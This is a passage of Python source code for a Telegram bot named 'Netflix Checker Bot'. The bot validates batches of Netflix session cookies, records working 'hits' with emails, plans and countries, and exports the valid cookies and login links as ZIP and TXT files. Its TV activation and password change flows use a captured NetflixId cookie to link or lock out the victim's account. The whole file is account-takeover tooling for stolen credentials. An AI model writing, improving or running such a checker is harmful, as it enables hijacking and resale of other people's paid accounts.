        except TelegramError:
            failed += 1
        except Exception:
            failed += 1

        await asyncio.sleep(0.05)
        if idx % 25 == 0:
            with contextlib.suppress(TelegramError):
                await status_msg.edit_text(
                    f"📣 Broadcasting… <b>{idx}</b>/{total} (✅ {sent} · ❌ {failed})",
                    parse_mode=ParseMode.HTML,
                )

    with contextlib.suppress(TelegramError):
        await status_msg.edit_text(
            "✅ <b>Broadcast complete</b>\n"
            "────────────────────\n"
            f"📤 Sent: <b>{sent}</b>\n"
            f"❌ Failed/blocked: <b>{failed}</b>\n"
            f"👥 Total: <b>{total}</b>",
            parse_mode=ParseMode.HTML,
        )


async def _start_broadcast(ctx, chat_id, source_msg, text):
    user_ids = get_all_user_ids()
    if not user_ids:
        await ctx.bot.send_message(chat_id, "No tracked users yet.")
        return
    status = await ctx.bot.send_message(
        chat_id,
        f"📣 Broadcasting to <b>{len(user_ids)}</b> users…",
        parse_mode=ParseMode.HTML,
    )
    try:
        await _run_broadcast(ctx, status, source_msg, text)
    except Exception as exc:
        log.exception("broadcast failed: %s", exc)
        with contextlib.suppress(TelegramError):
            await status.edit_text(f"⚠️ Broadcast error: {esc(exc)}", parse_mode=ParseMode.HTML)


async def cmd_broadcast(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """Owner-only: broadcast text or any message to all tracked users."""
    u = update.effective_user
    msg = update.effective_message
    if not u or not msg:
        return
    if u.id != OWNER_ID:
        await msg.reply_text("🚫 Owner only.")
        return

    target_msg = msg.reply_to_message
    text = " ".join(ctx.args).strip() if ctx.args else ""

    if not target_msg and not text:
        user_ids = get_all_user_ids()
        if not user_ids:
            await msg.reply_text("No tracked users yet.")
            return
        ST.flows[u.id] = {"type": "broadcast", "step": "await_msg"}
        await msg.reply_text(
            "📣 <b>Broadcast Mode</b>\n"
            "────────────────────\n"
            "Send the message you want to broadcast to <b>all users</b>.\n"
            "You can send: text, photo, video, document, voice or sticker.\n\n"
            "<i>Send /cancel to abort.</i>",
            parse_mode=ParseMode.HTML,
        )
        return

    await _start_broadcast(ctx, msg.chat_id, target_msg, text)


# ==================== COMMANDS ====================

def main_menu_text() -> str:
    return (
        "🍿 <b>Netflix Checker Bot</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        "📋 <b>Paste single cookie</b> → sends HIT card in chat\n"
        "📁 <b>Send .txt / .json / .zip</b> → auto ZIP + TXT + tier folders\n"
        "💬 <b>/feedback &lt;msg&gt;</b> → send feedback to owner\n"
        "💬 Or reply with <code>/check</code>\n\n"
        f"⚙️ Workers: <b>{ST.default_threads}</b> / max <b>{MAX_THREADS}</b>  ·  "
        f"Retries: <b>{ST.default_retries}</b>\n"
        "🌐 Mode: <b>Direct</b>\n\n"
        "👇 <i>Use the menu below</i>"
    )


async def cmd_start(update, ctx):
    await update.effective_message.reply_text(
        main_menu_text(),
        parse_mode=ParseMode.HTML,
        reply_markup=REPLY_KEYBOARD,
        disable_web_page_preview=True,
    )


async def cmd_help(update, ctx):
    await cmd_start(update, ctx)


async def cmd_id(update, ctx):
    u = update.effective_user
    mode = "🔓 Open to all users" if not ALLOWED_USER_IDS else "🔒 Restricted"
    await update.effective_message.reply_text(
        f"👤 <b>Your Info</b>\n"
        "────────────────────\n"
        f"User ID: <code>{u.id}</code>\n"
        f"Chat ID: <code>{update.effective_chat.id}</code>\n"
        f"Name: {esc(u.first_name)} {esc(u.last_name or '')}\n"
        f"Username: @{esc(u.username) if u.username else '—'}\n\n"
        f"Bot mode: <b>{mode}</b>",
        parse_mode=ParseMode.HTML,
    )


async def cmd_stats(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    msg = update.effective_message
    if not u or not msg:
        return
    if u.id != OWNER_ID and u.id not in ALLOWED_USER_IDS:
        await msg.reply_text("🚫 Owner only.")
        return

    s = _stats_snapshot()
    my_count = get_user_cookies_checked(u.id)

    lines = [
        "📊 <b>Bot Usage Statistics</b>",
        "────────────────────",
        f"👥 Total unique users: <b>{s['total']}</b>",
        f"🍪 Total cookies checked: <b>{s['total_cookies']}</b>",
        f"🍪 Your cookies checked: <b>{my_count}</b>",
        f"🟢 Active last 24h: <b>{s['d1']}</b>",
        f"🟢 Active last 7 days: <b>{s['d7']}</b>",
        f"🟢 Active last 30 days: <b>{s['d30']}</b>",
    ]

    if s["recent"]:
        lines.append("")
        lines.append("🕒 <b>Last 10 users</b>")
        for uid, username, first_name, last_name, last_seen, checked in s["recent"]:
            uname = f"@{esc(username)}" if username else "—"
            name = " ".join(x for x in (first_name, last_name) if x).strip() or "Unknown"
            lines.append(
                f"• <code>{uid}</code> · {uname} · {esc(name[:30])} · "
                f"🍪 <b>{int(checked or 0)}</b> · <i>{esc(last_seen or '')}</i>"
            )
    else:
        lines.append("")
        lines.append("No users tracked yet.")

    await msg.reply_text(
        "\n".join(lines),
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
    )


async def cmd_feedback(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    msg = update.effective_message
    u = update.effective_user
    if not msg or not u:
        return

    text = ""
    if msg.reply_to_message:
        texts = await extract_raw_texts(msg.reply_to_message)
        text = "\n".join(texts).strip()
    if not text and ctx.args:
        text = " ".join(ctx.args).strip()

    if not text:
        await msg.reply_text(
            "💬 <b>Send Feedback to Owner</b>\n"
            "────────────────────\n"
            "Usage:\n"
            "• <code>/feedback hi</code>\n"
            "• Reply to a message with <code>/feedback</code>",
            parse_mode=ParseMode.HTML,
        )
        return

    full_name = f"{u.first_name or ''} {u.last_name or ''}".strip() or "Unknown"
    username = f"@{u.username}" if u.username else "—"
    chat_id = update.effective_chat.id

    owner_text = (
        "📩 <b>New Feedback</b>\n"
        "────────────────────\n"
        f"👤 Name: {esc(full_name)}\n"
        f"🆔 User ID: <code>{u.id}</code>\n"
        f"🔗 Username: {esc(username)}\n"
        f"💬 Chat ID: <code>{chat_id}</code>\n\n"
        f"💬 Message:\n{esc(text[:3500])}"
    )

    sent = False
    try:
        await ctx.bot.send_message(
            OWNER_ID,
            owner_text,
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )
        sent = True
    except Exception as exc:
        log.warning("feedback send failed: %s", exc)

    if sent:
        await msg.reply_text("✅ Feedback sent to owner.")
    else:
        await msg.reply_text("⚠️ Could not deliver feedback right now.")


@restricted
async def cmd_check(update, ctx):
    msg = update.effective_message
    cookies = []
    if msg.reply_to_message:
        cookies = await extract_cookies_from_msg(msg.reply_to_message)
    if not cookies and ctx.args:
        raw = " ".join(ctx.args)
        cookies = extract_all_cookies_from_text(raw)
    if not cookies:
        await msg.reply_text(
            "💡 <b>How to start a check</b>\n"
            "────────────────────\n\n"
            "• Paste single cookie → HIT card in chat\n"
            "• Send <code>.txt</code> / <code>.json</code> / <code>.zip</code> → ZIP + TXT + flags\n"
            "• Reply with <code>/check</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    mode = "single" if len(cookies) == 1 else "bulk"
    await launch_job(update, ctx, cookies, mode=mode)


@restricted
async def cmd_status(update, ctx):
    job = ST.jobs.get(update.effective_chat.id)
    if not job:
        await update.effective_message.reply_text("📊 No job running in this chat.")
        return

    if job.done:
        pack = [r for r in job.results if r.status in ("HIT", "ON_HOLD", "FREE")]
        kb = InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("📦 ZIP", callback_data=f"res:zip:{job.job_no}"),
                    InlineKeyboardButton("📄 TXT", callback_data=f"res:txt:{job.job_no}"),
                ],
                [
                    InlineKeyboardButton("🍪 Cookies TXT", callback_data=f"res:cookies:{job.job_no}"),
                    InlineKeyboardButton("🔗 Login Links TXT", callback_data=f"res:links:{job.job_no}"),
                ],
            ]
        )
        await update.effective_message.reply_text(
            summary_text(job),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
            reply_markup=kb if pack else None,
        )
    else:
        await update.effective_message.reply_text(
            progress_text(job),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )


@restricted
async def cmd_stop(update, ctx):
    job = ST.jobs.get(update.effective_chat.id)
    if not job or job.done:
        await update.effective_message.reply_text("Nothing running.")
        return
    job.stop.set()
    await update.effective_message.reply_text(
        "🛑 <b>Stopping…</b>\n<i>In-flight checks will finish first.</i>",
        parse_mode=ParseMode.HTML,
    )


@restricted
async def cmd_cancel(update, ctx):
    uid = update.effective_user.id
    if uid in ST.flows:
        ST.flows.pop(uid, None)
        await update.effective_message.reply_text("✅ Flow cancelled.")
    else:
        await update.effective_message.reply_text("Nothing to cancel.")


@restricted
async def cmd_threads(update, ctx):
    if not ctx.args or not ctx.args[0].isdigit():
        await update.effective_message.reply_text(
            f"👥 <b>Workers</b>: {ST.default_threads} / max {MAX_THREADS}\n"
            f"Usage: <code>/threads 15</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    ST.default_threads = max(1, min(int(ctx.args[0]), MAX_THREADS))
    await update.effective_message.reply_text(
        f"✅ Workers set to <b>{ST.default_threads}</b> (max {MAX_THREADS})",
        parse_mode=ParseMode.HTML,
    )


@restricted
async def cmd_retries(update, ctx):
    if not ctx.args or not ctx.args[0].isdigit():
        await update.effective_message.reply_text(
            f"🔄 <b>Retries</b>: {ST.default_retries}\n"
            f"Usage: <code>/retries 1</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    ST.default_retries = max(1, min(int(ctx.args[0]), 3))
    await update.effective_message.reply_text(
        f"✅ Retries set to <b>{ST.default_retries}</b>",
        parse_mode=ParseMode.HTML,
    )


# ==================== HITS / EXPORT ====================

@restricted
async def cmd_hits(update, ctx):
    try:
        conn = sqlite3.connect(DB_PATH)
        rows = conn.execute(
            "SELECT email, tier, country, plan, price, timestamp "
            "FROM hits ORDER BY timestamp DESC LIMIT 25"
        ).fetchall()
        total = conn.execute("SELECT COUNT(*) FROM hits").fetchone()[0]
        conn.close()
    except Exception as e:
        await update.effective_message.reply_text(f"DB error: {e}")
        return
    if not rows:
        await update.effective_message.reply_text(
            "🏆 <b>No hits stored yet.</b>\nRun a check first.",
            parse_mode=ParseMode.HTML,
        )
        return
    lines = [
        f"🏆 <b>Hits</b>  <i>({total} total)</i>",
        "────────────────────",
        "",
    ]
    for email, tier, cc, plan, price, ts in rows:
        icon = {
            "ULTRA_PREMIUM": "👑", "PREMIUM": "⭐",
            "STANDARD": "✳️", "BASIC": "✴️",
        }.get(tier, "🔸")
        flag = country_flag(cc)
        lines.append(f"{icon} {flag} <code>{esc(email)}</code> — {esc(plan)} · {esc(cc)}")
    lines.append("\n📥 Use <code>/zip</code> or <code>/export</code> to download.")
    await update.effective_message.reply_text(
        "\n".join(lines),
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
    )


@restricted
async def cmd_export(update, ctx):
    job = ST.last_job.get(update.effective_chat.id)
    if job and job.results:
        pack = [r for r in job.results if r.status in ("HIT", "ON_HOLD", "FREE")]
        if pack:
            await send_results_zip(ctx.bot, update.effective_chat.id, pack,
                                   job_no=job.job_no,
                                   caption=f"📦 <b>{len(pack)}</b> accounts (ZIP + tiers + flags)")
            await send_results_txt(ctx.bot, update.effective_chat.id, pack,
                                   job_no=job.job_no,
                                   caption=f"📄 <b>{len(pack)}</b> accounts (TXT + links)")
            await send_cookies_txt(ctx.bot, update.effective_chat.id, pack,
                                   job_no=job.job_no,
                                   caption=f"🍪 <b>{len(pack)}</b> cookies only (TXT)")
            await send_links_txt(ctx.bot, update.effective_chat.id, pack,
                                 job_no=job.job_no,
                                 caption=f"🔗 <b>{len(pack)}</b> login links (TXT)")
            return
    try:
        conn = sqlite3.connect(DB_PATH)
        rows = conn.execute(
            "SELECT email, tier, country, plan, price, login_url, cookie "
            "FROM hits ORDER BY timestamp DESC"
        ).fetchall()
        conn.close()
    except Exception as e:
        await update.effective_message.reply_text(f"DB error: {e}")
        return
    if not rows:
        await update.effective_message.reply_text("📭 No hits to export.")
        return
    results = []
    for email, tier, cc, plan, price, url, cookie in rows:
        results.append(
            CheckResult(
                status="HIT", email=email, tier=tier,
                country_code=cc, plan=plan, price=price,
                login_url=url, cookie=cookie,
            )
        )
    await send_results_zip(ctx.bot, update.effective_chat.id, results,
                           caption=f"📦 <b>{len(results)}</b> hits (ZIP + tiers + flags)")
    await send_results_txt(ctx.bot, update.effective_chat.id, results,
                           caption=f"📄 <b>{len(results)}</b> hits (TXT + links)")
    await send_cookies_txt(ctx.bot, update.effective_chat.id, results,
                           caption=f"🍪 <b>{len(results)}</b> cookies only (TXT)")
    await send_links_txt(ctx.bot, update.effective_chat.id, results,
                         caption=f"🔗 <b>{len(results)}</b> login links (TXT)")


@restricted
async def cmd_zip(update, ctx):
    await cmd_export(update, ctx)


@restricted
async def cmd_clearhits(update, ctx):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("DELETE FROM hits")
    conn.commit()
    conn.close()
    ST.hits.clear()
    ST.hit_order.clear()
    ST.last_job.clear()
    ST.jobs_by_no.clear()
    await update.effective_message.reply_text(
        "🧹 <b>All hits cleared.</b>", parse_mode=ParseMode.HTML
    )


# ==================== CALLBACKS ====================

async def on_hit_action(update, ctx):
    q = update.callback_query
    parts = q.data.split(":")
    if len(parts) != 3:
        await q.answer("Invalid", show_alert=False)
        return
    _, action, hid_str = parts
    try:
        hid = int(hid_str)
    except ValueError:
        await q.answer("Invalid")
        return
    hit = ST.get_hit(hid)
    if not hit:
        await q.answer("Hit expired", show_alert=True)
        return

    uid = q.from_user.id

    if action == "tv":
        ST.flows[uid] = {"type": "tv", "step": "await_code", "hits": [hit]}
        await q.answer("TV flow started")
        await q.message.reply_text(
            f"📺 <b>TV Activation</b>\n"
            "────────────────────\n"
            f"Account: <code>{esc(hit.email)}</code>\n\n"
            "Send the numeric TV code (e.g. <code>12345678</code>).\n"
            "<i>Send /cancel to abort.</i>",
            parse_mode=ParseMode.HTML,
        )
        return

    if action == "pw":
        ST.flows[uid] = {
            "type": "pw", "step": "await_old",
            "hit": hit, "old": None, "new": None,
        }
        await q.answer("Password flow started")
        await q.message.reply_text(
            f"🔐 <b>Password Change</b>\n"
            "────────────────────\n"
            f"Account: <code>{esc(hit.email)}</code>\n\n"
            "Send the <b>current password</b>.\n"
            "<i>Message will be auto-deleted.</i>\n\n"
            "Send /cancel to abort.",
            parse_mode=ParseMode.HTML,
        )
        return

    await q.answer()


async def on_result_choice(update, ctx):
    q = update.callback_query
    m = re.match(r"^res:(zip|txt|cookies|links):(\d+)$", q.data)
    if not m:
        await q.answer("Invalid")
        return
    action, job_no_s = m.group(1), m.group(2)
    job_no = int(job_no_s)

    job = ST.jobs_by_no.get(job_no) or ST.last_job.get(q.message.chat_id)
    if not job:
        await q.answer("Results expired", show_alert=True)
        return

    pack = [r for r in job.results if r.status in ("HIT", "ON_HOLD", "FREE")]
    if not pack:
        await q.answer("No results to export", show_alert=True)
        return

    chat_id = q.message.chat_id

    if action == "zip":
        await q.answer("Sending ZIP…")
        await send_results_zip(
            ctx.bot, chat_id, pack, job_no=job.job_no,
            caption=f"📦 <b>Hits_Netflix_{job.job_no}.zip</b>\nChecked: <b>{job.total}</b> · Hits: <b>{job.active}</b>",
        )
    elif action == "txt":
        await q.answer("Sending TXT…")
        await send_results_txt(
            ctx.bot, chat_id, pack, job_no=job.job_no,
            caption=f"📄 <b>Hits_Netflix_{job.job_no}.txt</b>\nFlags + cookies + PC/TV/MOB links",
        )
    elif action == "cookies":
        await q.answer("Sending Cookies TXT…")
        await send_cookies_txt(
            ctx.bot, chat_id, pack, job_no=job.job_no,
            caption=f"🍪 <b>Hits_Netflix_Cookies_{job.job_no}.txt</b>\nCookies only",
        )
    elif action == "links":
        await q.answer("Sending Login Links TXT…")
        await send_links_txt(
            ctx.bot, chat_id, pack, job_no=job.job_no,
            caption=f"🔗 <b>Hits_Netflix_Links_{job.job_no}.txt</b>\nLogin links only",
        )


async def on_nav(update, ctx):
    q = update.callback_query
    await q.answer()
    if q.data == "nav:hits":
        await cmd_hits(update, ctx)


# ==================== TV FLOW ====================

@restricted
async def cmd_tv(update, ctx):
    items = ST.recent_hits_with_ids(30)
    if not items:
        await update.effective_message.reply_text("📺 No hits yet. Run a check first.")
        return
    buttons = [
        [InlineKeyboardButton(
            f"{country_flag(h.country_code)} {h.email} — {h.plan}",
            callback_data=f"tvpick:{hid}",
        )]
        for hid, h in items
    ]
    await update.effective_message.reply_text(
        "📺 <b>TV Activation</b>\n"
        "────────────────────\n"
        "Pick a cookie:",
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(buttons),
    )


async def on_tv_pick(update, ctx):
    q = update.callback_query
    uid = q.from_user.id
    hid = int(q.data.split(":")[1])
    hit = ST.get_hit(hid)
    if not hit:
        await q.answer("Hit expired", show_alert=True)
        return
    ST.flows[uid] = {"type": "tv", "step": "await_code", "hits": [hit]}
    await q.edit_message_text(
        f"📺 Send numeric TV code for <code>{esc(hit.email)}</code>.\n\n"
        "Send /cancel to abort.",
        parse_mode=ParseMode.HTML,
    )


async def _heartbeat(msg, text: str):
    while True:
        await asyncio.sleep(6)
        with contextlib.suppress(TelegramError):
            await msg.edit_text(text, parse_mode=ParseMode.HTML)


async def _run_tv(update, ctx, hits, code: str):
    msg = await update.effective_message.reply_text(
        f"⏳ <b>Activating</b> <code>{code}</code>\n"
        f"<i>Testing {len(hits)} cookie(s)…</i>",
        parse_mode=ParseMode.HTML,
    )
    hb = asyncio.create_task(_heartbeat(msg, f"⏳ Still trying {len(hits)} cookie(s)…"))
    try:
        success, message, email = await asyncio.to_thread(
            tv_activate,
            [(h.email, h.cookie) for h in hits],
            code,
        )
    finally:
        hb.cancel()
        with contextlib.suppress(BaseException):
            await hb

    if success:
        await msg.edit_text(
            f"✅ <b>Success!</b>\n"
            "────────────────────\n"
            f"{esc(message)}",
            parse_mode=ParseMode.HTML,
        )
    else:
        await msg.edit_text(
            f"❌ <b>Failed</b>\n"
            "────────────────────\n"
            f"{esc(message)}",
            parse_mode=ParseMode.HTML,
        )


# ==================== PASSWORD FLOW ====================

@restricted
async def cmd_password(update, ctx):
    items = ST.recent_hits_with_ids(30)
    if not items:
        await update.effective_message.reply_text("🔐 No hits yet. Run a check first.")
        return
    buttons = [
        [InlineKeyboardButton(
            f"{country_flag(h.country_code)} {h.email} — {h.plan}",
            callback_data=f"pwpick:{hid}",
        )]
        for hid, h in items
    ]
    await update.effective_message.reply_text(
        "🔐 <b>Password Change</b>\n"
        "────────────────────\n"
        "Pick a cookie:",
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(buttons),
    )


async def on_pw_pick(update, ctx):
    q = update.callback_query
    uid = q.from_user.id
    hid = int(q.data.split(":")[1])
    hit = ST.get_hit(hid)
    if not hit:
        await q.answer("Hit expired", show_alert=True)
        return
    ST.flows[uid] = {
        "type": "pw", "step": "await_old",
        "hit": hit, "old": None, "new": None,
    }
    await q.edit_message_text(
        f"🔐 Password change for <code>{esc(hit.email)}</code>\n\n"
        "Send the <b>current password</b>.\n"
        "<i>Message will be deleted after reading.</i>\n\n"
        "Send /cancel to abort.",
        parse_mode=ParseMode.HTML,
    )


async def _run_pw(update, ctx, hit, old, new):
    msg = await update.effective_message.reply_text(
        "⏳ <b>Changing password…</b>", parse_mode=ParseMode.HTML
    )
    parsed = auto_parse_cookies(hit.cookie)
    nfid = parsed.get("NetflixId", "")
    if not nfid:
        await msg.edit_text("❌ Could not extract NetflixId from cookie.")
        return
    success, message = await asyncio.to_thread(
        change_password, nfid, old, new
    )
    if success:
        await msg.edit_text(f"✅ <b>Success!</b>\n{esc(message)}", parse_mode=ParseMode.HTML)
    else:
        await msg.edit_text(f"❌ <b>Failed</b>\n{esc(message)}", parse_mode=ParseMode.HTML)


# ==================== MENU DISPATCHER ====================

async def menu_check(update, ctx):
    await update.effective_message.reply_text(
        "🍿 <b>Start a Check</b>\n"
        "────────────────────\n\n"
        "• 📋 <b>Single cookie</b> → HIT card in chat\n"
        "• 📁 <b>.txt / .json / .zip</b> → ZIP (tier folders) + TXT\n"
        "• 💬 <b>Reply</b> with <code>/check</code>\n"
        "• 💬 <b>/feedback &lt;msg&gt;</b> → message owner\n\n"
        "<b>Current settings</b>\n"
        f"👥 Workers: <b>{ST.default_threads}</b> / max <b>{MAX_THREADS}</b>\n"
        f"🔄 Retries: <b>{ST.default_retries}</b>\n"
        "🌐 Mode: <b>Direct</b>",
        parse_mode=ParseMode.HTML,
    )


async def menu_settings(update, ctx):
    await update.effective_message.reply_text(
        "⚙️ <b>Settings</b>\n"
        "────────────────────\n\n"
        f"👥 <b>Workers</b>: {ST.default_threads} / max {MAX_THREADS}\n"
        f"🔄 <b>Retries</b>: {ST.default_retries}\n"
        f"⏱ <b>Timeout/item</b>: {CHECK_TIMEOUT}s\n"
        f"📦 <b>Max cookies/job</b>: {MAX_COOKIES_PER_JOB}\n"
        "🌐 <b>Connection</b>: Direct (no proxy)\n\n"
        "────────────────────\n"
        "<b>Commands</b>\n"
        "<code>/threads N</code> — workers (max 30)\n"
        "<code>/retries N</code> — retries (max 3)\n"
        "<code>/feedback &lt;msg&gt;</code> — send feedback to owner\n"
        "<code>/stats</code> — usage stats (owner)\n"
        "<code>/broadcast</code> — broadcast to all users (owner)\n"
        "<code>/zip</code> — download last results\n"
        "<code>/clearhits</code> — clear DB",
        parse_mode=ParseMode.HTML,
    )


async def handle_menu_button(update, ctx, text: str):
    if text == MENU_CHECK:
        await menu_check(update, ctx)
    elif text == MENU_SETTINGS:
        await menu_settings(update, ctx)
    elif text == MENU_STATUS:
        await cmd_status(update, ctx)
    elif text == MENU_HITS:
        await cmd_hits(update, ctx)
    elif text == MENU_EXPORT:
        await cmd_export(update, ctx)
    elif text == MENU_TV:
        await cmd_tv(update, ctx)
    elif text == MENU_PASSWORD:
        await cmd_password(update, ctx)
    elif text == MENU_HELP:
        await cmd_start(update, ctx)


# ==================== GENERIC HANDLERS ====================

@restricted
async def handle_document(update, ctx):
    msg = update.effective_message
    uid = update.effective_user.id

    flow = ST.flows.get(uid)
    if flow:
        if flow.get("type") == "broadcast":
            ST.flows.pop(uid, None)
            await _start_broadcast(ctx, msg.chat_id, msg, None)
            return
        return

    texts = await extract_raw_texts(msg)
    if not texts:
        await msg.reply_text(
            "❌ Unsupported or empty file.\n"
            "Send <code>.txt</code>, <code>.json</code>, or <code>.zip</code> (under 25 MB).",
            parse_mode=ParseMode.HTML,
        )
        return
    cookies = []
    for t in texts:
        cookies.extend(extract_all_cookies_from_text(t))
    cookies = dedupe(cookies)
    if not cookies:
        await msg.reply_text("❌ No cookies found in that file.")
        return
    await launch_job(update, ctx, cookies, mode="bulk", bulk_file=True)


async def handle_media(update, ctx):
    u = update.effective_user
    msg = update.effective_message
    if not u or not msg:
        return
    flow = ST.flows.get(u.id)
    if flow and flow.get("type") == "broadcast":
        ST.flows.pop(u.id, None)
        await _start_broadcast(ctx, msg.chat_id, msg, None)


@restricted
async def handle_text(update, ctx):
    msg = update.effective_message
    uid = update.effective_user.id
    text = (msg.text or "").strip()
    if not text:
        return

    if text in MENU_BUTTONS:
        if uid in ST.flows:
            ST.flows.pop(uid, None)
            with contextlib.suppress(TelegramError):
                await msg.reply_text(
                    "⚡ Flow cancelled — switching to menu.",
                    parse_mode=ParseMode.HTML,
                )
        await handle_menu_button(update, ctx, text)
        return

    flow = ST.flows.get(uid)
    if flow:
        if flow.get("type") == "broadcast":
            ST.flows.pop(uid, None)
            await _start_broadcast(ctx, msg.chat_id, msg, None)
            return

        if flow["type"] == "tv" and flow["step"] == "await_code":
            code = re.sub(r"\D", "", text)[:12]
            if not code:
                await msg.reply_text(
                    "❌ Send digits only (e.g. <code>12345678</code>).",
                    parse_mode=ParseMode.HTML,
                )
                return
            ST.flows.pop(uid, None)
            await _run_tv(update, ctx, flow["hits"], code)
            return

        if flow["type"] == "pw":
            if flow["step"] == "await_old":
                flow["old"] = text
                flow["step"] = "await_new"
                with contextlib.suppress(TelegramError):
                    await msg.delete()
                await update.effective_chat.send_message(
                    "Now send the <b>new password</b>.\n"
                    "<i>Message will be deleted after reading.</i>\n\n"
                    "Send /cancel to abort.",
                    parse_mode=ParseMode.HTML,
                )
                return
            if flow["step"] == "await_new":
                flow["new"] = text
                with contextlib.suppress(TelegramError):
                    await msg.delete()
                ST.flows.pop(uid, None)
                await _run_pw(update, ctx, flow["hit"], flow["old"], text)
                return

    low = text.lower()
    looks_like_cookie = (
        "netflixid" in low
        or "nfvdid" in low
        or "securenetflixid" in low
    )
    if looks_like_cookie:
        cookies = extract_all_cookies_from_text(text)
        mode = "single" if len(cookies) == 1 else "bulk"
        await launch_job(update, ctx, cookies, mode=mode)


async def track_all_updates(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    if u and not u.is_bot:
        track_user(u)


async def on_error(update, ctx):
    log.exception("Unhandled error", exc_info=ctx.error)


# ==================== BOOTSTRAP ====================

async def post_init(app):
    try:
        init_db(DB_PATH)
    except Exception:
        pass
    init_users_db()
    loop = asyncio.get_running_loop()
    loop.set_default_executor(
        ThreadPoolExecutor(max_workers=MAX_THREADS, thread_name_prefix="chk")
    )
    await app.bot.set_my_commands(
        [
            ("start", "🏠 Main menu"),
            ("check", "🍿 Start a check"),
            ("status", "📊 Job status"),
            ("stop", "🛑 Stop job"),
            ("zip", "📥 Download ZIP"),
            ("export", "📥 Download ZIP"),
            ("hits", "🏆 Recent hits"),
            ("tv", "📺 TV activation"),
            ("password", "🔐 Change password"),
            ("threads", "👥 Set workers (max 30)"),
            ("retries", "🔄 Set retries"),
            ("feedback", "💬 Send feedback to owner"),
            ("stats", "📊 Bot usage stats (owner)"),
            ("broadcast", "📣 Broadcast to all users (owner)"),
            ("clearhits", "🧹 Clear hits DB"),
            ("cancel", "❌ Cancel active flow"),
            ("id", "👤 Your ID"),
        ]
    )
    log.info(
        "Bot ready. owner=%s mode=%s workers=%s/%s retries=%s timeout=%ss direct-only",
        OWNER_ID,
        "OPEN" if not ALLOWED_USER_IDS else "RESTRICTED",
        ST.default_threads,
        MAX_THREADS,
        ST.default_retries,
        CHECK_TIMEOUT,
    )


def main():
    if not TOKEN:
        raise SystemExit("TELEGRAM_BOT_TOKEN not set")

    # Longer timeouts — fixes telegram.error.TimedOut on slow connections
    request = HTTPXRequest(
        connect_timeout=15.0,
        read_timeout=30.0,
        write_timeout=30.0,
        pool_timeout=5.0,
    )
    get_updates_request = HTTPXRequest(
        connect_timeout=15.0,
        read_timeout=40.0,
        write_timeout=30.0,
        pool_timeout=5.0,
    )

    app = (
        ApplicationBuilder()
        .token(TOKEN)
        .request(request)
        .get_updates_request(get_updates_request)
        .concurrent_updates(True)
        .post_init(post_init)
        .build()
    )

    app.add_handler(TypeHandler(Update, track_all_updates), group=-1)

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("id", cmd_id))
    app.add_handler(CommandHandler("feedback", cmd_feedback))
    app.add_handler(CommandHandler("stats", cmd_stats))
    app.add_handler(CommandHandler(["broadcast", "sendall", "bcast"], cmd_broadcast))
    app.add_handler(CommandHandler("check", cmd_check))
    app.add_handler(CommandHandler("status", cmd_status))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CommandHandler("threads", cmd_threads))
    app.add_handler(CommandHandler("retries", cmd_retries))
    app.add_handler(CommandHandler("hits", cmd_hits))
    app.add_handler(CommandHandler("export", cmd_export))
    app.add_handler(CommandHandler("zip", cmd_zip))
    app.add_handler(CommandHandler("clearhits", cmd_clearhits))
    app.add_handler(CommandHandler("tv", cmd_tv))
    app.add_handler(CommandHandler("password", cmd_password))

    app.add_handler(CallbackQueryHandler(on_hit_action, pattern=r"^h:"))
    app.add_handler(CallbackQueryHandler(on_result_choice, pattern=r"^res:"))
    app.add_handler(CallbackQueryHandler(on_nav, pattern=r"^nav:"))
    app.add_handler(CallbackQueryHandler(on_tv_pick, pattern=r"^tvpick:"))
    app.add_handler(CallbackQueryHandler(on_pw_pick, pattern=r"^pwpick:"))

    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(
        MessageHandler(
            filters.PHOTO | filters.VIDEO | filters.VOICE
            | filters.AUDIO | filters.ANIMATION | filters.Sticker.ALL,
            handle_media,
        )
    )
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    app.add_error_handler(on_error)

    log.info("Starting polling…")
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
